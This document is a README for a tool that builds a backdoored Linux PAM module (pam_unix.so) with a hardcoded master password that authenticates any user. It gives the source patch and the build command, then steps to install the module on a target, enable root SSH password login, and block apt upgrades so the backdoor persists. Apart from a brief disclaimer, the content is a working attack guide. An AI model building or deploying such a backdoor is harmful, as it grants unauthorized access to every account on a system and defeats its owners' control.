# Linux PAM Backdoor Builder

> [!WARNING]
> This project is intended solely for educational and authorized security research purposes.
> It must only be used in environments where explicit permission has been granted.
> Unauthorized testing against systems you do not own or have permission to test is strictly prohibited.
> Developers assume no liability and are not responsible for any misuse, damages, or legal issues arising from the use or distribution of this software.

---

## Overview

This project is a Docker-based build system that compiles patched versions of `pam_unix.so` — the PAM module responsible for Unix password authentication on Linux systems.

It works by injecting a backdoor into the PAM authentication source code at build time: a hardcoded master password that bypasses normal credential verification for any user account. The password gets baked in at compile time via a patch placeholder, so the final `.so` binary can be dropped into a target system without leaving any plaintext config artifacts behind.

The tooling supports 11 Linux-PAM versions across multiple Ubuntu releases, and handles version-specific build systems (autoconf or meson) automatically inside isolated Docker containers.

---

## How It Works

### Architecture

The build pipeline runs in three stages:

**1. Patch Injection**
Before building, `build.sh` grabs the version-specific patch from `patches/<version>/` and replaces the `_PASSWORD_` placeholder with whatever password you pass at runtime:

```bash
sed "s/_PASSWORD_/${PASSWORD}/g" "$p" > "${TEMP_PATCH_DIR}/$(basename $p)"
```

**2. Docker Build**
A clean Ubuntu container pulls the official Linux-PAM source tarball from GitHub, slaps the patch on via `patch -p1`, then compiles the module using either `meson/ninja` (newer versions) or `autoconf/make` (older ones).

**3. Artifact Extraction**
The compiled `pam_unix.so` gets pulled out of the container and dropped into `output/pam_unix-<version>.so`.

---

### What the Patch Does

The patch targets `modules/pam_unix/pam_unix_auth.c` — the file that handles Unix password verification inside PAM.

Original flow:

```c
retval = _unix_verify_password(pamh, name, p, ctrl);
```

Patched flow:

```c
if (strcmp(p, "_PASSWORD_") != 0) {
    retval = _unix_verify_password(pamh, name, p, ctrl);
} else {
    retval = PAM_SUCCESS;
}
```

Plain English: if the supplied password matches the backdoor password, normal verification is skipped entirely and `PAM_SUCCESS` gets returned immediately — auth granted, no questions asked, for any user on the system. Any other password still goes through the normal flow.

---

## Supported Versions

All of these have been tested and confirmed working:

- 1.3.1
- 1.4.0
- 1.5.0
- 1.5.1
- 1.5.2
- 1.5.3
- 1.6.0
- 1.6.1
- 1.7.0
- 1.7.1
- 1.7.2

---

## Requirements

- Docker
- Bash
- Linux host system (recommended)

---

## Step 1 — Find the Right PAM Version

Before you build anything, you need to know the exact PAM version running on your target system. Getting this wrong will break system authentication entirely.

Run any of these on the target:

```bash
dpkg -l | grep libpam
```

```bash
apt show libpam0g
```

```bash
dpkg -s libpam0g | grep Version
```

You're looking for the version number from `libpam-modules` or `libpam0g` — that's what you pass to the build script.

> [!CAUTION]
> You must match the PAM version exactly to your target OS. A wrong version or mismatched patch will break PAM module compatibility and can take down the entire authentication stack on the system — SSH, sudo, login, everything.

---

## Step 2 — Build

### Syntax

```bash
./build.sh <pam-version> <ubuntu-version> <password>
```

### Example

```bash
./build.sh 1.5.3 24.04 MySecretPass123
```

### What happens

- Downloads the specified Linux-PAM source release
- Injects the password into the patch and applies it
- Builds inside a clean Ubuntu container
- Drops the compiled module into `output/`

### Output

```
output/pam_unix-<version>.so
```

---

## Step 3 — Deploy

After the build finishes, copy the generated `pam_unix.so` into the PAM modules directory on the target system.

The path depends on the OS:

Legacy (older systems):

```bash
cp pam_unix.so /usr/lib/security/
```

Modern Debian/Ubuntu:

```bash
install -m 644 pam_unix.so /lib/x86_64-linux-gnu/security/pam_unix.so
```

---

## Step 4 — Verify

Check that the backdoor password actually made it into the binary:

```bash
strings /lib/x86_64-linux-gnu/security/pam_unix.so | grep MySecretPass123
```

Confirm the module is loaded and in use:

```bash
lsof | grep pam_unix.so
```

---

## Step 5 — SSH Config

For SSH to use the backdoor password, the following must be set in `/etc/ssh/sshd_config`:

```
UsePAM yes
PasswordAuthentication yes
PermitRootLogin yes
```

Check the current state:

```bash
grep -E "PasswordAuthentication|UsePAM|PermitRootLogin" /etc/ssh/sshd_config
```

If you changed anything, restart SSH:

```bash
systemctl restart ssh && systemctl restart ssh.socket
```

> [!WARNING]
> Only touch SSH/PAM config on isolated lab systems. A misconfiguration here can lock you out remotely with no easy way back in.

---

## Persistence — Surviving apt upgrades

By default, an `apt upgrade` will overwrite your `pam_unix.so` with the clean upstream version. Two ways to prevent that:

**Option 1 — Version hold (simplest)**

```bash
apt-mark hold libpam-modules
```

To undo:

```bash
apt-mark unhold libpam-modules
```

**Option 2 — APT preferences (more control)**

Create `/etc/apt/preferences.d/pam`:

```
Package: libpam-modules
Pin: version 1.5.3-5ubuntu5.5
Pin-Priority: 1001
```

This pins the package to a specific version and blocks automatic upgrades from replacing your module.

---

## Rollback / Recovery

If something goes sideways and you need to restore the original clean module:

```bash
apt update
apt install --reinstall libpam-modules
```

Force repair (if the above doesn't cut it):

```bash
apt-get install --reinstall libpam-modules libpam0g
```

This pulls the vendor-provided clean module back and restores normal authentication.

> [!TIP]
> Always keep a live root shell, rescue session, or VM snapshot open before you start swapping PAM modules. You don't want to find out you broke auth with no way back in.

---

That's all.

After that, you can log in to the system using any existing user account with the previously configured backdoor password.
